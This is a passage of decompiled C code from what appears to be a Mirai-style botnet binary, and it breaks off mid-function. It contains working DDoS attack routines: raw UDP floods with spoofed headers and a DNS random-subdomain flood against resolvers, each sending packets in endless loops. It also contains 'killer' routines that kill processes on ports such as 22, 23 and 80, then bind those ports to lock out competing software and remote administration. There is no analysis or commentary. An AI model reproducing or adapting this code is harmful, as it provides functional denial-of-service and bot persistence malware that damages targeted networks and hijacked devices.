  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_00014960);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,DAT_00014964);
  table_unlock_val(0x15);
  uVar8 = table_retrieve_val(0x15,local_2c);
  __fd = socket(2,3,0x11);
  if (__fd != -1) {
    local_30 = 1;
    iVar9 = setsockopt(__fd,0,3,&local_30,4);
    if (iVar9 != -1) {
      local_30 = 0;
      uVar1 = DAT_00014960;
      if (param_1 != 0) {
        puVar13 = *(undefined4 **)(iVar14 + DAT_00014968);
        do {
          iVar14 = local_30;
          puVar10 = (undefined1 *)calloc(0x80,1);
          *(undefined1 **)((int)pvVar7 + iVar14 * 4) = puVar10;
          *puVar10 = 0x45;
          puVar10[1] = uVar2;
          uVar5 = htons((uint16_t)((uint)((local_2c[0] + 0x20) * 0x10000) >> 0x10));
          *(uint16_t *)(puVar10 + 2) = uVar5;
          uVar5 = htons(__hostshort);
          *(uint16_t *)(puVar10 + 4) = uVar5;
          puVar10[8] = uVar3;
          if (cVar4 != '\0') {
            uVar5 = htons(0x4000);
            *(uint16_t *)(puVar10 + 6) = uVar5;
          }
          puVar10[9] = 0x11;
          *(undefined4 *)(puVar10 + 0x10) = *(undefined4 *)(param_2 + local_30 * 0x18 + 0x10);
          *(undefined4 *)(puVar10 + 0xc) = *puVar13;
          uVar5 = htons(__hostshort_00);
          *(uint16_t *)(puVar10 + 0x14) = uVar5;
          uVar5 = htons(__hostshort_01);
          *(uint16_t *)(puVar10 + 0x16) = uVar5;
          uVar5 = htons((uint16_t)((uint)((local_2c[0] + 0xc) * 0x10000) >> 0x10));
          *(uint16_t *)(puVar10 + 0x18) = uVar5;
          *(undefined4 *)(puVar10 + 0x1c) = 0xffffffff;
          util_memcpy(puVar10 + 0x20,uVar8,local_2c[0]);
          local_30 = local_30 + 1;
          uVar1 = DAT_00014960;
        } while (local_30 < (int)param_1);
      }
      do {
        do {
          local_30 = 0;
        } while (param_1 == 0);
        do {
          iVar14 = param_2 + local_30 * 0x18;
          __buf = *(void **)((int)pvVar7 + local_30 * 4);
          if (*(byte *)(iVar14 + 0x14) < 0x20) {
            uVar11 = ntohl(*(uint32_t *)(iVar14 + 0x10));
            uVar12 = rand_next();
            uVar11 = htonl(uVar11 + (uVar12 >> *(sbyte *)(param_2 + local_30 * 0x18 + 0x14)));
            *(uint32_t *)((int)__buf + 0x10) = uVar11;
          }
          if (__hostshort == uVar1) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar6;
          }
          if (__hostshort_00 == uVar1) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x14) = uVar6;
          }
          if (__hostshort_01 == uVar1) {
            uVar6 = rand_next();
            *(undefined2 *)((int)__buf + 0x16) = uVar6;
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar6 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar6;
          *(undefined2 *)((int)__buf + 0x1a) = 0;
          uVar6 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                  local_2c[0] + 0xc);
          __addr = (sockaddr *)(param_2 + local_30 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          *(undefined2 *)((int)__buf + 0x1a) = uVar6;
          sendto(__fd,__buf,local_2c[0] + 0x20,0x4000,__addr,0x10);
          local_30 = local_30 + 1;
        } while (local_30 < (int)param_1);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_method_udpdns @ 0001496c ----

void attack_method_udpdns(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  char cVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  byte bVar6;
  ushort __hostshort;
  ushort __hostshort_00;
  ushort __hostshort_01;
  ushort __hostshort_02;
  uint16_t uVar7;
  undefined2 uVar8;
  void *pvVar9;
  int iVar10;
  undefined4 uVar11;
  int __fd;
  int iVar12;
  undefined1 *puVar13;
  char cVar14;
  char *pcVar15;
  sockaddr *__addr;
  char *pcVar16;
  void *__buf;
  char *pcVar17;
  char *pcVar18;
  uint uVar19;
  undefined4 *puVar20;
  int iVar21;
  int local_34;
  int local_2c [2];
  
  iVar21 = DAT_00014e94 + 0x14984;
  pvVar9 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  __hostshort = attack_get_opt_int(param_3,param_4,3,DAT_00014e98);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,DAT_00014e98);
  __hostshort_01 = attack_get_opt_int(param_3,param_4,7,0x35);
  __hostshort_02 = attack_get_opt_int(param_3,param_4,9,DAT_00014e98);
  bVar6 = attack_get_opt_int(param_3,param_4,0,0xc);
  iVar10 = attack_get_opt_str(param_3,param_4,8,0);
  uVar11 = get_dns_resolver();
  if (iVar10 != 0) {
    local_34 = util_strlen(iVar10);
    __fd = socket(2,3,0x11);
    if (__fd != -1) {
      local_2c[0] = 1;
      iVar12 = setsockopt(__fd,0,3,local_2c,4);
      if (iVar12 != -1) {
        local_2c[0] = 0;
        uVar19 = (uint)bVar6;
        if (param_1 != 0) {
          puVar20 = *(undefined4 **)(iVar21 + DAT_00014e9c);
          do {
            iVar21 = local_2c[0];
            puVar13 = (undefined1 *)calloc(600,1);
            *puVar13 = 0x45;
            *(undefined1 **)((int)pvVar9 + iVar21 * 4) = puVar13;
            puVar13[1] = uVar3;
            uVar7 = htons((uint16_t)(((local_34 + uVar19 & 0xffff) + 0x2f) * 0x10000 >> 0x10));
            *(uint16_t *)(puVar13 + 2) = uVar7;
            uVar7 = htons(__hostshort);
            *(uint16_t *)(puVar13 + 4) = uVar7;
            puVar13[8] = uVar4;
            if (cVar5 != '\0') {
              uVar7 = htons(0x4000);
              *(uint16_t *)(puVar13 + 6) = uVar7;
            }
            *(undefined4 *)(puVar13 + 0x10) = uVar11;
            puVar13[9] = 0x11;
            *(undefined4 *)(puVar13 + 0xc) = *puVar20;
            uVar7 = htons(__hostshort_00);
            *(uint16_t *)(puVar13 + 0x14) = uVar7;
            uVar7 = htons(__hostshort_01);
            *(uint16_t *)(puVar13 + 0x16) = uVar7;
            uVar7 = htons((short)(local_34 + uVar19) + 0x1b);
            *(uint16_t *)(puVar13 + 0x18) = uVar7;
            uVar7 = htons(__hostshort_02);
            *(uint16_t *)(puVar13 + 0x1c) = uVar7;
            uVar7 = htons(0x100);
            *(uint16_t *)(puVar13 + 0x1e) = uVar7;
            uVar7 = htons(1);
            *(uint16_t *)(puVar13 + 0x20) = uVar7;
            puVar13[0x28] = bVar6;
            pcVar16 = puVar13 + uVar19 + 0x29;
            pcVar17 = pcVar16 + 1;
            util_memcpy(pcVar17,iVar10,local_34 + 1);
            pcVar18 = pcVar16;
            if (local_34 < 1) {
              cVar14 = '\0';
            }
            else {
              cVar14 = '\0';
              pcVar15 = (char *)(iVar10 + -1);
              do {
                pcVar15 = pcVar15 + 1;
                cVar2 = cVar14 + '\x01';
                if (*pcVar15 == '.') {
                  *pcVar18 = cVar14;
                  cVar2 = '\0';
                  pcVar18 = pcVar17;
                }
                cVar14 = cVar2;
                pcVar17 = pcVar17 + 1;
              } while (pcVar15 != (char *)(iVar10 + -1) + local_34);
            }
            *pcVar18 = cVar14;
            uVar7 = htons(1);
            *(uint16_t *)(pcVar16 + local_34 + 2) = uVar7;
            uVar7 = htons(1);
            local_2c[0] = local_2c[0] + 1;
            *(uint16_t *)(pcVar16 + local_34 + 4) = uVar7;
          } while (local_2c[0] < (int)param_1);
        }
        uVar1 = DAT_00014e98;
        local_34 = local_34 + uVar19;
        do {
          do {
            local_2c[0] = 0;
          } while (param_1 == 0);
          do {
            __buf = *(void **)((int)pvVar9 + local_2c[0] * 4);
            if (__hostshort == uVar1) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 4) = uVar8;
            }
            if (__hostshort_00 == uVar1) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 0x14) = uVar8;
            }
            if (__hostshort_01 == uVar1) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 0x16) = uVar8;
            }
            if (__hostshort_02 == uVar1) {
              uVar8 = rand_next();
              *(undefined2 *)((int)__buf + 0x1c) = uVar8;
            }
            rand_alpha_str((int)__buf + 0x29,uVar19);
            *(undefined2 *)((int)__buf + 10) = 0;
            uVar8 = checksum_generic(__buf,0x14);
            *(undefined2 *)((int)__buf + 10) = uVar8;
            *(undefined2 *)((int)__buf + 0x1a) = 0;
            uVar8 = checksum_tcpudp(__buf,(int)__buf + 0x14,*(undefined2 *)((int)__buf + 0x18),
                                    local_34 + 0x1b);
            __addr = (sockaddr *)(param_2 + local_2c[0] * 0x18);
            *(undefined4 *)(__addr->sa_data + 2) = uVar11;
            *(undefined2 *)((int)__buf + 0x1a) = uVar8;
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
            sendto(__fd,__buf,local_34 + 0x2f,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while( true );
      }
      close(__fd);
    }
  }
  return;
}

// ---- attack_method_udpplain @ 00014ea0 ----

void attack_method_udpplain(size_t param_1,sockaddr *param_2,undefined4 param_3,undefined4 param_4)

{
  char cVar1;
  ushort __hostshort;
  ushort __hostshort_00;
  uint16_t uVar2;
  void *pvVar3;
  void *pvVar4;
  uint uVar5;
  void *pvVar6;
  int __fd;
  uint32_t uVar7;
  uint uVar8;
  int *piVar9;
  size_t sVar10;
  undefined4 *puVar11;
  bool bVar12;
  undefined4 *local_50;
  uint16_t local_48;
  sockaddr local_38;
  
  pvVar3 = calloc(param_1,4);
  pvVar4 = calloc(param_1,4);
  uVar8 = DAT_00015160;
  __hostshort = attack_get_opt_int(param_3,param_4,7,DAT_00015160);
  __hostshort_00 = attack_get_opt_int(param_3,param_4,6,uVar8);
  uVar5 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar1 = attack_get_opt_int(param_3,param_4,1);
  local_38.sa_family = 0;
  local_38.sa_data[0] = '\0';
  local_38.sa_data[1] = '\0';
  local_38.sa_data[2] = '\0';
  local_38.sa_data[3] = '\0';
  local_38.sa_data[4] = '\0';
  local_38.sa_data[5] = '\0';
  local_38.sa_data[6] = '\0';
  local_38.sa_data[7] = '\0';
  local_38.sa_data[8] = '\0';
  local_38.sa_data[9] = '\0';
  local_38.sa_data[10] = '\0';
  local_38.sa_data[0xb] = '\0';
  local_38.sa_data[0xc] = '\0';
  local_38.sa_data[0xd] = '\0';
  if (__hostshort_00 == uVar8) {
    local_48 = rand_next();
  }
  else {
    local_48 = htons(__hostshort_00);
  }
  if (param_1 != 0) {
    piVar9 = (int *)((int)pvVar4 + -4);
    sVar10 = 0;
    puVar11 = (undefined4 *)((int)pvVar3 + -4);
    do {
      while( true ) {
        pvVar6 = calloc(DAT_00015160,1);
        bVar12 = __hostshort == DAT_00015160;
        puVar11 = puVar11 + 1;
        *puVar11 = pvVar6;
        if (bVar12) {
          uVar2 = rand_next();
        }
        else {
          uVar2 = htons(__hostshort);
        }
        *(uint16_t *)param_2->sa_data = uVar2;
        __fd = socket(2,2,0x11);
        piVar9 = piVar9 + 1;
        *piVar9 = __fd;
        if (__fd == -1) {
          return;
        }
        local_38.sa_data[2] = '\0';
        local_38.sa_data[3] = '\0';
        local_38.sa_data[4] = '\0';
        local_38.sa_data[5] = '\0';
        local_38.sa_data._0_2_ = local_48;
        local_38.sa_family = 2;
        bind(__fd,&local_38,0x10);
        if ((byte)param_2[1].sa_data[2] < 0x20) break;
        sVar10 = sVar10 + 1;
        connect(__fd,param_2,0x10);
        param_2 = (sockaddr *)(param_2[1].sa_data + 6);
        if (sVar10 == param_1) goto LAB_00015038;
      }
      uVar7._0_2_ = param_2[1].sa_family;
      uVar7._2_1_ = param_2[1].sa_data[0];
      uVar7._3_1_ = param_2[1].sa_data[1];
      uVar7 = ntohl(uVar7);
      uVar8 = rand_next();
      uVar7 = htonl(uVar7 + (uVar8 >> param_2[1].sa_data[2]));
      sVar10 = sVar10 + 1;
      *(uint32_t *)(param_2->sa_data + 2) = uVar7;
      connect(__fd,param_2,0x10);
      param_2 = (sockaddr *)(param_2[1].sa_data + 6);
    } while (sVar10 != param_1);
  }
LAB_00015038:
  local_50 = (undefined4 *)((int)pvVar3 + -4);
  uVar5 = uVar5 & 0xffff;
  while (param_1 != 0) {
    while (cVar1 == '\0') {
      sVar10 = 0;
      piVar9 = (int *)((int)pvVar4 + -4);
      puVar11 = local_50;
      do {
        puVar11 = puVar11 + 1;
        piVar9 = piVar9 + 1;
        sVar10 = sVar10 + 1;
        send(*piVar9,(void *)*puVar11,uVar5,0x4000);
      } while (sVar10 != param_1);
      if (param_1 == 0) goto LAB_00015090;
    }
    sVar10 = 0;
    piVar9 = (int *)((int)pvVar4 + -4);
    puVar11 = local_50;
    do {
      puVar11 = puVar11 + 1;
      pvVar3 = (void *)*puVar11;
      rand_str(pvVar3,uVar5);
      sVar10 = sVar10 + 1;
      piVar9 = piVar9 + 1;
      send(*piVar9,pvVar3,uVar5,0x4000);
    } while (sVar10 != param_1);
  }
LAB_00015090:
  do {
  } while( true );
}

// ---- checksum_generic @ 00015164 ----

uint checksum_generic(ushort *param_1,uint param_2)

{
  ushort *puVar1;
  uint uVar2;
  ushort *puVar3;
  
  if (param_2 < 2) {
    uVar2 = 0;
  }
  else {
    uVar2 = 0;
    puVar3 = (ushort *)((int)param_1 + (param_2 - 2 & 0xfffffffe) + 2);
    do {
      puVar1 = param_1 + 1;
      uVar2 = uVar2 + *param_1;
      param_1 = puVar1;
    } while (puVar1 != puVar3);
    param_2 = param_2 & 1;
    param_1 = puVar3;
  }
  if (param_2 == 1) {
    uVar2 = uVar2 + (byte)*param_1;
  }
  uVar2 = (uVar2 & 0xffff) + (uVar2 >> 0x10);
  return ~(uVar2 + (uVar2 >> 0x10)) & 0xffff;
}

// ---- checksum_tcpudp @ 000151cc ----

uint checksum_tcpudp(int param_1,ushort *param_2,int param_3,int param_4)

{
  uint uVar1;
  uint16_t uVar2;
  ushort *puVar3;
  uint uVar5;
  int iVar6;
  uint uVar7;
  uint uVar8;
  ushort *puVar4;
  
  uVar1 = DAT_00015280;
  uVar8 = *(uint *)(param_1 + 0xc);
  uVar7 = *(uint *)(param_1 + 0x10);
  if (param_4 < 2) {
    iVar6 = 0;
  }
  else {
    iVar6 = 0;
    uVar5 = param_4 - 2U >> 1;
    puVar3 = param_2;
    do {
      puVar4 = puVar3 + 1;
      iVar6 = iVar6 + (uint)*puVar3;
      puVar3 = puVar4;
    } while (param_2 + uVar5 + 1 != puVar4);
    param_4 = (param_4 - 2U) + uVar5 * -2;
    param_2 = param_2 + uVar5 + 1;
  }
  if (param_4 == 1) {
    iVar6 = iVar6 + (uint)(byte)*param_2;
  }
  uVar5 = uVar8 & DAT_00015280;
  uVar2 = htons((ushort)*(byte *)(param_1 + 9));
  for (uVar7 = (uint)uVar2 +
               param_3 + uVar5 + (uVar8 >> 0x10) + (uVar7 >> 0x10) + (uVar7 & uVar1) + iVar6;
      uVar7 >> 0x10 != 0; uVar7 = (uVar7 & uVar1) + (uVar7 >> 0x10)) {
  }
  return ~uVar7 & 0xffff;
}

// ---- killer_kill_by_port @ 00015284 ----

int killer_kill_by_port(uint16_t param_1)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  bool bVar4;
  uint16_t uVar5;
  int iVar6;
  char *pcVar7;
  int iVar8;
  undefined4 uVar9;
  DIR *__dirp;
  dirent64 *pdVar10;
  ssize_t sVar11;
  DIR *__dirp_00;
  __pid_t __pid;
  int iVar12;
  byte *pbVar13;
  uint uVar14;
  int iVar15;
  undefined4 *local_2254;
  undefined4 local_224c;
  undefined4 local_2248;
  undefined4 local_2244;
  undefined4 local_2240;
  undefined2 local_223c;
  undefined2 local_223a;
  undefined1 local_2238;
  undefined4 local_222c;
  undefined1 local_2228 [512];
  char acStack_2028 [4096];
  char acStack_1028 [4100];
  
  acStack_2028[0] = '\0';
  acStack_2028[1] = '\0';
  acStack_2028[2] = '\0';
  acStack_2028[3] = '\0';
  memset(acStack_2028 + 4,0,DAT_000157f0);
  acStack_1028[0] = '\0';
  acStack_1028[1] = '\0';
  acStack_1028[2] = '\0';
  acStack_1028[3] = '\0';
  memset(acStack_1028 + 4,0,DAT_000157f0);
  local_222c = 0;
  memset(local_2228,0,DAT_000157f4);
  local_224c = 0;
  local_2248 = 0;
  local_2244 = 0;
  local_2240 = 0;
  uVar5 = ntohs(param_1);
  util_itoa(uVar5,0x10,&local_223c);
  iVar6 = util_strlen(&local_223c);
  if (iVar6 == 2) {
    local_2238 = 0;
    local_223a = local_223c;
    local_223c = (undefined2)DAT_000157f8;
  }
  table_unlock_val(0xd);
  table_unlock_val(0xe);
  table_unlock_val(0xf);
  table_unlock_val(0x11);
  pcVar7 = (char *)table_retrieve_val(0x11,0);
  iVar6 = open(pcVar7,0);
  if (iVar6 == -1) {
    iVar6 = 0;
  }
  else {
LAB_0001537c:
    do {
      do {
        do {
          do {
            iVar8 = util_fdgets(&local_222c,0x200,iVar6);
            if (iVar8 == 0) goto LAB_000154d4;
            uVar14 = local_222c & 0xff;
            if (uVar14 == 0 || uVar14 == 0x3a) {
              iVar8 = 0;
            }
            else {
              iVar8 = 0;
              pbVar13 = (byte *)&local_222c;
              do {
                pbVar13 = pbVar13 + 1;
                uVar14 = (uint)*pbVar13;
                iVar8 = iVar8 + 1;
              } while (uVar14 != 0 && uVar14 != 0x3a);
            }
          } while (uVar14 == 0);
          iVar12 = iVar8 + 2;
          iVar15 = iVar12;
          if ((local_2228[iVar8 + -2] & 0xdf) != 0) {
            pbVar13 = (byte *)((int)&local_222c + iVar12);
            do {
              pbVar13 = pbVar13 + 1;
              iVar15 = iVar15 + 1;
            } while ((*pbVar13 & 0xdf) != 0);
          }
          bVar2 = false;
          pbVar13 = (byte *)((int)&local_222c + iVar12);
          local_2228[iVar15 + -4] = 0;
          uVar9 = util_strlen(pbVar13);
          iVar8 = util_stristr(pbVar13,uVar9,&local_223c);
        } while (iVar8 == -1);
        bVar3 = false;
        iVar8 = 0;
        pbVar13 = (byte *)((int)&local_222c + iVar15 + 2);
        iVar15 = iVar15 + 1;
        do {
          bVar1 = *pbVar13;
          while( true ) {
            iVar15 = iVar15 + 1;
            iVar12 = iVar15;
            if (bVar1 == 0) {
              if (!bVar2) goto LAB_0001537c;
              goto LAB_0001549c;
            }
            pbVar13 = pbVar13 + 1;
            if (bVar1 == 9 || bVar1 == 0x20) break;
            bVar4 = false;
            if ((!bVar3) || (iVar8 = iVar8 + 1, bVar3 = bVar4, iVar8 != 1)) goto LAB_0001546c;
            bVar1 = *pbVar13;
            if (*pbVar13 == 0x41) {
              bVar2 = true;
            }
          }
          bVar3 = true;
LAB_0001546c:
        } while (iVar8 != 7);
      } while (!bVar2);
      if ((bVar1 & 0xdf) != 0) {
        pbVar13 = (byte *)((int)&local_222c + iVar15);
        do {
          pbVar13 = pbVar13 + 1;
          iVar12 = iVar12 + 1;
        } while ((*pbVar13 & 0xdf) != 0);
      }
LAB_0001549c:
      pbVar13 = (byte *)((int)&local_222c + iVar15);
      local_2228[iVar12 + -4] = 0;
      iVar8 = util_strlen(pbVar13);
    } while (0xf < iVar8);
    util_strcpy(&local_224c,pbVar13);
LAB_000154d4:
    local_2254 = &local_224c;
    close(iVar6);
    iVar6 = util_strlen(local_2254);
    if (iVar6 == 0) {
      table_lock_val(0xd);
      table_lock_val(0xe);
      table_lock_val(0xf);
      table_lock_val(0x11);
      iVar6 = 0;
    }
    else {
      pcVar7 = (char *)table_retrieve_val(0xd,0);
      __dirp = opendir(pcVar7);
      if (__dirp == (DIR *)0x0) {
        iVar6 = 0;
      }
      else {
        iVar6 = 0;
        iVar8 = DAT_000157fc + 0x15518;
LAB_00015514:
        pdVar10 = readdir64(__dirp);
        if (pdVar10 != (dirent64 *)0x0) {
          while( true ) {
            if (iVar6 != 0) {
              iVar6 = 1;
              goto LAB_00015728;
            }
            if (9 < (byte)pdVar10->d_name[0] - 0x30) break;
            pcVar7 = pdVar10->d_name;
            uVar9 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_2028,uVar9);
            iVar15 = util_strlen(acStack_2028);
            util_strcpy(acStack_2028 + iVar15,pcVar7);
            iVar15 = util_strlen(acStack_2028);
            uVar9 = table_retrieve_val(0xe,0);
            util_strcpy(acStack_2028 + iVar15,uVar9);
            sVar11 = readlink(acStack_2028,acStack_1028,0x1000);
            if (sVar11 == -1) break;
            uVar9 = table_retrieve_val(0xd,0);
            util_strcpy(acStack_2028,uVar9);
            iVar15 = util_strlen(acStack_2028);
            util_strcpy(acStack_2028 + iVar15,pcVar7);
            iVar15 = util_strlen(acStack_2028);
            uVar9 = table_retrieve_val(0xf,0);
            util_strcpy(acStack_2028 + iVar15,uVar9);
            __dirp_00 = opendir(acStack_2028);
            if (__dirp_00 == (DIR *)0x0) break;
LAB_00015608:
            pdVar10 = readdir64(__dirp_00);
            if (pdVar10 != (dirent64 *)0x0) {
              while( true ) {
                if (iVar6 != 0) goto LAB_0001570c;
                util_zero(acStack_1028,0x1000);
                uVar9 = table_retrieve_val(0xd,0);
                util_strcpy(acStack_2028,uVar9);
                iVar15 = util_strlen(acStack_2028);
                util_strcpy(acStack_2028 + iVar15,pcVar7);
                iVar15 = util_strlen(acStack_2028);
                uVar9 = table_retrieve_val(0xf,0);
                util_strcpy(acStack_2028 + iVar15,uVar9);
                iVar15 = util_strlen(acStack_2028);
                util_strcpy(acStack_2028 + iVar15,iVar8);
                iVar15 = util_strlen(acStack_2028);
                util_strcpy(acStack_2028 + iVar15,pdVar10->d_name);
                sVar11 = readlink(acStack_2028,acStack_1028,0x1000);
                if (sVar11 == -1) break;
                uVar9 = util_strlen(acStack_1028);
                iVar15 = util_stristr(acStack_1028,uVar9,local_2254);
                if (iVar15 == -1) break;
                __pid = util_atoi(pcVar7,10);
                kill(__pid,9);
                pdVar10 = readdir64(__dirp_00);
                iVar6 = 1;
                if (pdVar10 == (dirent64 *)0x0) goto LAB_0001570c;
              }
              goto LAB_00015608;
            }
LAB_0001570c:
            closedir(__dirp_00);
            pdVar10 = readdir64(__dirp);
            if (pdVar10 == (dirent64 *)0x0) goto LAB_00015728;
          }
          goto LAB_00015514;
        }
LAB_00015728:
        closedir(__dirp);
      }
      sleep(1);
      table_lock_val(0xd);
      table_lock_val(0xe);
      table_lock_val(0xf);
    }
  }
  return iVar6;
}

// ---- killer_init @ 00015800 ----

void killer_init(void)

{
  uint16_t uVar1;
  __pid_t _Var2;
  undefined1 *puVar3;
  undefined4 uVar4;
  int iVar5;
  int iVar6;
  ssize_t sVar7;
  DIR *__dirp;
  dirent64 *pdVar8;
  int iVar9;
  int iVar10;
  char *pcVar11;
  int iVar12;
  char *pcVar13;
  int *piVar14;
  bool bVar15;
  undefined8 uVar16;
  int local_2120;
  uint local_211c;
  int local_2110;
  int local_210c;
  sockaddr sStack_2108;
  sockaddr sStack_20f8;
  sockaddr sStack_20e8;
  sockaddr sStack_20d8;
  sockaddr sStack_20c8;
  sockaddr sStack_20b8;
  char acStack_20a8 [64];
  undefined1 auStack_2068 [64];
  char acStack_2028 [4096];
  char acStack_1028 [4100];
  
  local_211c = __time64(0);
  _Var2 = fork();
  iVar12 = DAT_00015f88 + 0x15840;
  **(__pid_t **)(iVar12 + DAT_00015f8c) = _Var2;
  if (_Var2 < 1 && _Var2 != -1) {
    sleep(5);
    puVar3 = (undefined1 *)malloc(0x1000);
    iVar5 = DAT_00015f94;
    piVar14 = *(int **)(iVar12 + DAT_00015f90);
    *puVar3 = 0;
    *piVar14 = (int)puVar3;
    *(undefined4 *)(iVar5 + 0x15888) = 0;
    table_unlock_val(0xd);
    table_unlock_val(0xe);
    uVar4 = table_retrieve_val(0xd,0);
    iVar12 = util_strcpy(acStack_1028,uVar4);
    pcVar13 = acStack_1028 + iVar12;
    _Var2 = getpid();
    uVar4 = util_itoa(_Var2,10,acStack_2028);
    iVar12 = util_strcpy(pcVar13,uVar4);
    uVar4 = table_retrieve_val(0xe,0);
    iVar5 = util_strcpy(pcVar13 + iVar12,uVar4);
    iVar6 = open(acStack_1028,0);
    if (iVar6 != -1) {
      close(iVar6);
      table_lock_val(0xd);
      table_lock_val(0xe);
      sVar7 = readlink(acStack_1028,(char *)*piVar14,DAT_00015f98);
      if (sVar7 != -1) {
        *(undefined1 *)(*piVar14 + sVar7) = 0;
      }
      util_zero(acStack_1028,pcVar13 + iVar12 + (iVar5 - (int)acStack_1028));
      iVar12 = 400;
      local_2120 = 0;
      while( true ) {
        table_unlock_val(0xd);
        pcVar13 = (char *)table_retrieve_val(0xd,0);
        __dirp = opendir(pcVar13);
        if (__dirp == (DIR *)0x0) break;
        table_lock_val(0xd);
        uVar1 = htons((uint16_t)DAT_00015f9c);
        killer_kill_by_port(uVar1);
        uVar1 = htons((uint16_t)DAT_00015fa0);
        killer_kill_by_port(uVar1);
        uVar1 = htons((uint16_t)DAT_00015fa4);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x50);
        killer_kill_by_port(uVar1);
        uVar1 = htons((uint16_t)DAT_00015fa8);
        killer_kill_by_port(uVar1);
        uVar1 = htons((uint16_t)DAT_00015fac);
        killer_kill_by_port(uVar1);
        uVar1 = htons((uint16_t)DAT_00015fb0);
        killer_kill_by_port(uVar1);
        uVar1 = htons((uint16_t)DAT_00015fb4);
        killer_kill_by_port(uVar1);
        uVar1 = htons(0x16);
        killer_kill_by_port(uVar1);
        sStack_2108.sa_data._0_2_ = htons(0x16);
        sStack_20f8.sa_data._0_2_ = htons(0x17);
        sStack_20e8.sa_data._0_2_ = htons((uint16_t)DAT_00015fb8);
        sStack_20d8.sa_data._0_2_ = htons(0x50);
        sStack_20b8.sa_data._0_2_ = htons((uint16_t)DAT_00015fbc);
        sStack_20c8.sa_data._0_2_ = htons((uint16_t)DAT_00015fc0);
        iVar5 = socket(2,1,0);
        if (iVar5 != -1) {
          bind(iVar5,&sStack_2108,0x10);
          listen(iVar5,1);
        }
        uVar1 = htons(0x17);
        iVar5 = killer_kill_by_port(uVar1);
        if (iVar5 == 0) {
          uVar1 = htons((uint16_t)DAT_00015fb8);
          iVar5 = killer_kill_by_port(uVar1);
          if (iVar5 == 0) {
            uVar1 = htons(0x50);
            iVar5 = killer_kill_by_port(uVar1);
            if (iVar5 == 0) {
              uVar1 = htons((uint16_t)DAT_00015fc0);
              iVar5 = killer_kill_by_port(uVar1);
              if (iVar5 == 0) {
                uVar1 = htons((uint16_t)DAT_00015fbc);
                killer_kill_by_port(uVar1);
              }
            }
          }
        }
        iVar5 = socket(2,1,0);
        if (iVar5 != -1) {
          bind(iVar5,&sStack_20f8,0x10);
          listen(iVar5,1);
        }
        iVar5 = socket(2,1,0);
        if (iVar5 != -1) {
          bind(iVar5,&sStack_20e8,0x10);
          listen(iVar5,1);
        }
        iVar5 = socket(2,1,0);
        if (iVar5 != -1) {
          bind(iVar5,&sStack_20d8,0x10);
          listen(iVar5,1);
        }
        iVar5 = socket(2,1,0);
        if (iVar5 != -1) {
          bind(iVar5,&sStack_20c8,0x10);
          listen(iVar5,1);
        }
        iVar6 = socket(2,1,0);
        iVar5 = iVar12;
        if (iVar6 != -1) {
          bind(iVar6,&sStack_20b8,0x10);
          listen(iVar6,1);
        }
LAB_00015ba8:
        pdVar8 = readdir64(__dirp);
        iVar12 = iVar5;
        if (pdVar8 != (dirent64 *)0x0) {
LAB_00015bb8:
          iVar5 = iVar12;
          if ((byte)pdVar8->d_name[0] - 0x30 < 10) {
            pcVar13 = pdVar8->d_name;
            iVar5 = atoi(pcVar13);
            local_2120 = local_2120 + 1;
            if (iVar5 <= iVar12) {
              uVar16 = __time64(0);
              iVar6 = (int)((ulonglong)uVar16 >> 0x20) -
                      (((int)local_211c >> 0x1f) + (uint)((uint)uVar16 < local_211c));
              bVar15 = 600 < (uint)uVar16 - local_211c;
              if (0 < (int)(iVar6 + (uint)bVar15) == SBORROW4(-iVar6,(uint)bVar15)) {
                bVar15 = 400 < iVar5;
                iVar5 = iVar12;
                if ((bVar15) &&
                   (((uint)(local_2120 * -0x33333333) >> 1 | local_2120 * -0x80000000) <=
                    DAT_00015fc4)) goto LAB_00015e4c;
              }
              else {
                iVar5 = 400;
              }
              goto LAB_00015ba8;
            }
            local_211c = __time64(0);
            table_unlock_val(0xd);
            table_unlock_val(0xe);
            uVar4 = table_retrieve_val(0xd,0);
            iVar12 = util_strcpy(acStack_20a8,uVar4);
            pcVar11 = acStack_20a8 + iVar12;
            iVar12 = util_strcpy(pcVar11,pcVar13);
            uVar4 = table_retrieve_val(0xe,0);
            util_strcpy(pcVar11 + iVar12,uVar4);
            uVar4 = table_retrieve_val(0xd,0);
            iVar12 = util_strcpy(auStack_2068,uVar4);
            puVar3 = auStack_2068 + iVar12;
            iVar12 = util_strcpy(puVar3,pcVar13);
            uVar4 = table_retrieve_val(0x1e,0);
            util_strcpy(puVar3 + iVar12,uVar4);
            table_lock_val(0xd);
            table_lock_val(0xe);
            sVar7 = readlink(acStack_20a8,acStack_2028,DAT_00015f98);
            if (sVar7 != -1) {
              acStack_2028[sVar7] = '\0';
              table_unlock_val(0x1f);
              uVar4 = table_retrieve_val(0x1f,0);
              iVar12 = util_stristr(acStack_2028,sVar7 + -1,uVar4);
              if (iVar12 != -1) {
                unlink(acStack_2028);
                kill(iVar5,9);
              }
              table_lock_val(0x1f);
              _Var2 = getpid();
